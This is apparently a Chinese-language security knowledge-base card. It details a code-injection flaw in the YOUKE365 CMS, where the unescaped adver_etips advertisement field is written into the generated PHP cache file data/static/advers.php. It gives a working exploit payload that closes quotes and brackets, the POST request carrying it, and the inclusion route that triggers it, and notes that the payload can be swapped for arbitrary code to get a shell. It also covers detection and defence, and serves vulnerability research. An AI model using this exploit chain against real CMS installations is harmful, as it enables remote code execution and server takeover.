---
id: web-php-rce-youke365-adver-etips-unescaped-cache-php-array-code-injection
title: YOUKE365 后台广告 adver_etips 未 addslashes 拼入缓存 PHP 数组：write_cache 生成 data/static/advers.php 时用引号/括号上下闭合注入代码（htmlspecialchars 禁 > 时以 ;array(array(' 续接）
type: scenario
domain: web
path: web/php/rce
technique: youke365-adver-etips-cache-php-array-code-injection
tags:
- php
- code-injection
- cache
- code-audit
- cms
- youke365
- php-array-injection
- getshell
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1443
  verified_at: '2026-12-20T22:34:33+08:00'
  notes: 已对照原文与图01-13核对：write_cache 拼 data/static/<name>.php（IN_YOUKE365 守卫）、advers_cache 中 adver_etips 未 addslashes（options_cache/adver_name/url/code 均转义）、yk365_advers 表 adver_etips 为 VARCHAR、adver.php saveadd/saveedit 后 update_cache(advers)、PoC 上下闭合写 phpinfo 与图11-13一致；直接访问被守卫拦截需 include 点，与原文一致。原文未给受影响版本，未设 affected_versions；作者/团队名未入卡。
url: /docs/web/php/rce/web-php-rce-youke365-adver-etips-unescaped-cache-php-array-code-injection/
draft: false
kb_aliases:
- YOUKE365 缓存代码注入
- adver_etips 代码注入
- write_cache PHP 数组注入
- 缓存文件 PHP 代码注入
- htmlspecialchars 禁 > 上下闭合注入
- array(array(' 续接
- advers_cache 注入
---

## 一句话结论

当 CMS 把数据库内容拼进生成的 PHP 缓存文件、且某个字段漏掉 addslashes 时，可把 PHP 代码写进 `data/static/<name>.php` 的静态数组定义：在单引号字符串值里先闭合字符串与 `array(` 的括号、写入任意 PHP，再重新打开 `array(array('` 让文件剩余部分仍语法合法（原文 PoC `\')); phpinfo()  ;array(array(\'`，因全局转义所以请求里单引号写成 `\'`；写入后该行是 `'adver_etips' => ''));phpinfo() ;array(array(','`）。生成文件带 `if (!defined('IN_YOUKE365')) exit('Access Denied');` 守卫，直接访问无效，需要找 CMS 内的 include 点触发。

## 原理

- **write_cache**：`file = ROOT_PATH.'data/static/'.$cache_name.'.php'`，`fwrite` 写入固定的 `<?php\r\n//File name...\r\n\r\nif (!defined('IN_YOUKE365')) exit('Access Denied');\r\n\r\n` 后直接拼接 `$cache_data`，再补 `\r\n?>` —— `$cache_data` 是 PHP 源码。
- **调用链**：后台 `app/admin/controller/adver.php` 的 `saveadd`（`$Db->insert($table,$data)` 后）与 `saveedit`（`$Db->update($table,$data,$Where)` 后）都调用 `update_cache('advers')`；`update_cache` 把名字转成数组逐个 `call_user_func($entry.'_cache')` → `advers_cache()`；`advers_cache` 执行 `SELECT * FROM yk365_advers ORDER BY adver_id DESC`，先拼 `"\$static_data = array(\r\n"`，再为每条记录拼 `'<adver_id>' => array(...)`，其中 `adver_name`、`adver_url`、`adver_code` 经过 `addslashes()`，而 `adver_etips` 是 `'adver_etips' => '".$ad['adver_etips']."'`，**未转义**。
- **对照 options_cache**：`option_name` 与 `option_value` 都 `addslashes()`，内容在单引号内，无法闭合单引号注入，该分支不可用 —— 提示审计时要逐字段看谁漏了 addslashes。
- **字段类型限制**：`yk365_advers` 表中 `adver_id/adver_days/adver_date/adver_status/adver_type` 为 INT/TINYINT（存不了字符串），其它会被拼出的未转义字段里只有 `adver_etips` 是 VARCHAR，可存任意字符串并成功注入。
- **全局过滤与上下闭合**：CMS 全局采用 htmlspecialchars 转义，`>` 变成 `&gt;` 无法使用（不能用 `?>` 闭合 PHP 标签），同时请求里的引号需按 `\'` 提交（全局转义处理后写入缓存的只剩 `'`）。PoC 内容 `\')); phpinfo()  ;array(array(\'` 写入后成为：

  ```php
  'adver_etips' => ''));phpinfo() ;array(array('',
  'adver_days' => '0',
  'adver_date' => '1534304211'
  ),
  ...
  ```

  - `'adver_etips' => '` 之后第一个 `'` 闭合字符串成为空串；
  - `))` 关闭当前记录的 `array(...)` 与外层 `$static_data = array(...)`；
  - `;` 结束语句，`phpinfo()` 等任意 PHP 代码执行；
  - `;array(array('` 重新打开数组：下一行的 `'adver_days' => '0'`、`'adver_date'` 成为这个新数组的键，行尾原有 `\r\n\t),` 与循环结束后的 `);` 把括号收回来，文件整体仍是合法 PHP。
- **为什么需要 include 而不是直接访问**：缓存文件第 6 行 `if (!defined('IN_YOUKE365')) exit('Access Denied');`，直接请求 data/static/advers.php 会退出；只有从已 `define('IN_YOUKE365')` 的 CMS 入口 include（如 `load_cache()` 的 `@require($cache_file)`，或路由 require 的文件）时，注入代码才会执行。原文搜索 `load_cache` 无任何调用传 `'advers'`，因此从路由找到另一条 include 路径（见关联卡）。

## 触发条件

- 攻击者能进后台并访问广告管理（adver.php）的添加/编辑功能（原文前提：先通过 SQL 注入进入后台）。
- `adver_etips` 未 addslashes 且数据库类型为 VARCHAR（能存字符串）。
- 存在全局 htmlspecialchars/转义过滤（`>` 不可用、引号需按 `\'` 提交）。
- 能以已定义 `IN_YOUKE365` 的上下文 include 到 `data/static/advers.php`（CMS 自带 `load_cache('advers')` 未被调用，要配合路由/包含点）。

## 利用步骤

1. 审计 `app/common/common/cache.php`：`write_cache` 把 `$cache_data` 直接拼进 `data/static/<name>.php`；`update_cache` 以 `call_user_func($entry.'_cache')` 按名字调用各 `*_cache` 函数。
2. 对比 `options_cache`（全 addslashes）与 `advers_cache`（`adver_etips` 漏 addslashes），查表结构确认 `adver_etips` 为 VARCHAR 可存字符串。
3. 找到后台广告保存入口 `adver.php`（`act=saveadd` / `saveedit`），保存后调用 `update_cache('advers')` 重写缓存。
4. 在广告编辑页的「过期提示」（adver_etips）填入 PoC `\')); phpinfo()  ;array(array(\'`（前端有长度限制时用 Burp 改包或改前端）。
5. 提交 `act=saveedit&adver_id=1` 等 → `data/static/advers.php` 被重写，出现 `'adver_etips' => ''));phpinfo() ;array(array(',`。
6. 直接访问 `data/static/advers.php` 被 `if (!defined('IN_YOUKE365')) exit('Access Denied')` 拦截；找到 CMS 内 include 点（路由 require）触发执行。
7. 把 `phpinfo()` 换成任意 PHP 载荷即可 getshell。

## PoC

```text
# 广告编辑保存（POST，adver_etips 为注入字段）
act=saveedit&adver_id=1&adver_type=1&adver_name=...&adver_code=...&adver_days=0
adver_etips=\')); phpinfo()  ;array(array(\'

# 写入 data/static/advers.php 后的对应行（示意）
'adver_etips' => ''));phpinfo() ;array(array('',
'adver_days' => '0',
'adver_date' => '1534304211'
),
);
```

触发执行需该文件在 CMS 入口内被 include（原文：`/home/weblink.html?controller=../../data/static/advers`，见关联卡）。

## 变体与关联

- 触发包含链：[[web-php-file-inclusion-youke365-pathinfo-array-merge-controller-traversal-require]]（同一 CMS 的 getParamByPathinfo + array_merge 覆盖 controller → 路径穿越 require 本缓存文件）。
- 同类「缓存/配置 PHP 文件写入代码」：[[web-php-framework-thinkphp32-fs-cache-php-webshell]]、[[web-php-rce-74cms-site-domain-config-var-export-injection]]、[[web-php-rce-dedecms-v6-template-rand-string-mix-param-file-write]]、[[web-php-rce-cscms-plugins-setting-save-rewrite-file-write]]。
- 变体：只禁 `>` 时用 `;` + 重新开数组（本卡）；不禁 `?>` 时直接 `?>` 结束并写代码更简单；字段被 addslashes 时改找未转义字段/数组键/数值类型（原文 options 分支因全转义不可用）。
- 边界：字段类型不能存字符串、缓存改 JSON/序列化、没有可 include 的触发点时，单独注入只落盘不执行。

## 检测与防御

- 检测：后台保存后 `data/static/*.php` 出现非预期 PHP 语句（phpinfo/eval/system/assert 等）或数组行出现不配对引号/括号；缓存文件修改时间异常。
- 防御：所有拼进 PHP 源码的字段统一 addslashes（或 `var_export`/`json_encode` 生成数据）并校验字段类型；写入时拒绝引号/括号/分号；缓存文件放 Web 根外或无固定路径可被 require；配置/缓存目录不可写（`chmod` 0777 过宽）；及时修补/升级。
- 审计提示：逐个 `*_cache()`/`write_cache` 调用点核对字段是否 addslashes，注意字段类型能否存字符串，以及是否存在 `load_cache(该名字)` 或可包含到该文件的入口。
